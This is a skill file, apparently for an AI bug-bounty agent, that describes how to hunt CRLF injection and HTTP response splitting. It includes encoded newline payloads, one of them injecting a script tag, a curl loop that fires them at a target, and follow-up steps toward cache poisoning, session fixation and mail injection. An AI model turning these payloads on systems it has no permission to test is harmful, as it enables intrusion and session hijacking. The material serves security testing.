---
name: hunt-crlf
part: test
description: "Hunt CRLF injection and HTTP response splitting in redirects, headers, filenames, cookies and email fields. Tests raw, double-encoded and unicode newline variants, then proves a new header, cookie or response body with a negative control. 中文触发词：CRLF、响应拆分、头部注入、换行注入"
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-crlf: newline injection

## MISSION
Find a place where user input reaches a header, redirect, filename or mail field without newline normalization. Prove that a newline creates a new header, cookie or response segment, not merely a strange string in the body.

## IRON RULES
1. Test the exact sink: Location, Set-Cookie, Content-Disposition, custom headers, mail headers, log lines.
2. Use a unique marker for the injected header: `X-Crlf-Canary: <random>`.
3. Try raw, percent-encoded, double-encoded and unicode newline forms.
4. A newline in the body is not response splitting. The injected value must change the header block.
5. A 302 with a reflected newline is a lead until the response contains the new header.
6. Test the same parameter in a cacheable endpoint; a split response can poison the cache.
7. Record the raw response bytes; a client that normalizes newlines hides the bug.

## DEPTH CONTRACT
- **L1** parameter reflection in body → **L2** header reflection → **L3** new header or cookie → **L4** response split or cache poison → **L5** downstream impact.
- Exhaustion: every redirect, filename, language, return URL and header-echo endpoint tested with each encoding.
- Re-entry: new endpoint, new proxy, new cache rule, new mail template.

## PAYLOADS
```text
%0d%0aX-Crlf-Canary:%20yes
%0aX-Crlf-Canary:%20yes
%0d%0a%0d%0a<script>alert(1)</script>
%250d%250aX-Crlf-Canary:%20yes
%E5%98%8A%E5%98%8DX-Crlf-Canary:%20yes
%23%0d%0aX-Crlf-Canary:%20yes
```

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; C="$O/crlf"; mkdir -p "$C"
canary="X-Crlf-$(head -c 4 /dev/urandom | base64 | tr -dc 'a-z0-9')"

for u in "https://$T/redirect?next=https://example.com" "https://$T/?lang=en" "https://$T/download?file=a.txt"; do
  for p in "%0d%0a$canary:%20yes" "%250d%250a$canary:%20yes"; do
    curl -sk -D "$C/headers.txt" -o "$C/body.txt" "${u}${p}" >/dev/null
    grep -qi "$canary" "$C/headers.txt" && echo "HIT $u $p" | tee -a "$C/hits.txt"
  done
done
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | newline appears only in body | keep as reflection, test header sink |
| B | header appears but value truncated | try `%0d%0a ` and unicode variants |
| C | proxy normalizes | test direct origin, alternate port, HTTP/1.0 |
| D | cacheable endpoint | test cache key and second identity |
| E | cookie injection | check scope and path; test session fixation |
| F | mail or log sink | test recipient injection and log forging |

## OUTPUT
```
$O/crlf/hits.txt
$O/crlf/headers.txt
$O/crlf/body.txt
```

## HANDOFF
Cache impact -> `hunt-cache-poison`; cookie/session -> `hunt-session`; mail -> `hunt-email-injection`; report -> `report-director`.

## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.
